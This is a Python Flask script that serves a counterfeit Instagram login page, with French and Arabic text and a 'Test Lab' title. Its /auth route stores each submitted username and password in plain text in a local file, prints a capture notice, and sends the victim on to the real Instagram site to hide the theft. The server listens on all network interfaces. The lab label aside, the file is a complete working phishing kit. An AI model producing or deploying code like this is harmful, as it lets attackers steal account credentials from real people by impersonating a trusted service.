from flask import Flask, request, redirect

app = Flask(__name__)

@app.route('/')
def index():
    return '''
    <!DOCTYPE html>
    <html lang="fr">
    <head>
        <meta charset="UTF-8">
        <title>Secure Login Portal - Test Lab</title>
        <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.0.0/css/all.min.css">
        <style>
            body {
                background-color: #fafafa;
                font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
                display: flex;
                justify-content: center;
                align-items: center;
                height: 100vh;
                margin: 0;
            }
            .login-container {
                background-color: #fff;
                border: 1px solid #dbdbdb;
                padding: 40px;
                width: 350px;
                text-align: center;
                box-sizing: border-box;
                border-radius: 4px;
            }
            /* تنسيق الحاوية العلوية للأيقونة والنص */
            .logo-area {
                margin-bottom: 25px;
                color: #262626;
            }
            .logo-icon {
                font-size: 40px;
                color: #0095f6; /* لون أزرق احترافي */
                margin-bottom: 10px;
            }
            .logo-text {
                font-size: 20px;
                font-weight: bold;
                letter-spacing: -0.5px;
            }
            input[type="text"], input[type="password"] {
                width: 100%;
                padding: 10px;
                margin-bottom: 8px;
                border: 1px solid #dbdbdb;
                border-radius: 3px;
                background-color: #fafafa;
                box-sizing: border-box;
                font-size: 12px;
            }
            input:focus {
                border-color: #a8a8a8;
                outline: none;
            }
            .btn-login {
                width: 100%;
                background-color: #0095f6;
                color: white;
                border: none;
                border-radius: 4px;
                padding: 8px 0;
                font-weight: bold;
                font-size: 14px;
                cursor: pointer;
                margin-top: 8px;
            }
            .divider {
                margin: 20px 0;
                color: #8e8e8e;
                font-size: 12px;
                display: flex;
                align-items: center;
            }
            .divider::before, .divider::after {
                content: "";
                flex: 1;
                background: #dbdbdb;
                height: 1px;
                margin: 0 10px;
            }
        </style>
    </head>
    <body>

        <div class="login-container">
            <div class="logo-area">
                <div class="logo-icon"><i class="fas fa-shield-alt"></i></div>
                <div class="logo-text">Se connecter à Instagram</div>
            </div>
            
            <form action="/auth" method="POST">
                <input type="text" name="user_login" placeholder="اسم المستخدم أو البريد الإلكتروني" required>
                <input type="password" name="user_password" placeholder="كلمة المرور" required>
                <button type="submit" class="btn-login">تسجيل الدخول</button>
            </form>
            
            <div class="divider">أو</div>
            <p style="color: #385185; font-size: 14px; font-weight: bold; cursor: pointer;">تسجيل الدخول بواسطة حساب آخر</p>
        </div>

    </body>
    </html>
    '''

@app.route('/auth', methods=['POST'])
def auth():
    username = request.form.get('user_login')
    password = request.form.get('user_password')
    
    with open("captured_data.txt", "a", encoding="utf-8") as f:
        f.write(f"User: {username} | Pass: {password}\n")
        
    print(f"\n[+] [مختبر الفحص] تم استلام بيانات: {username}\n")
    return redirect("https://www.instagram.com")

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)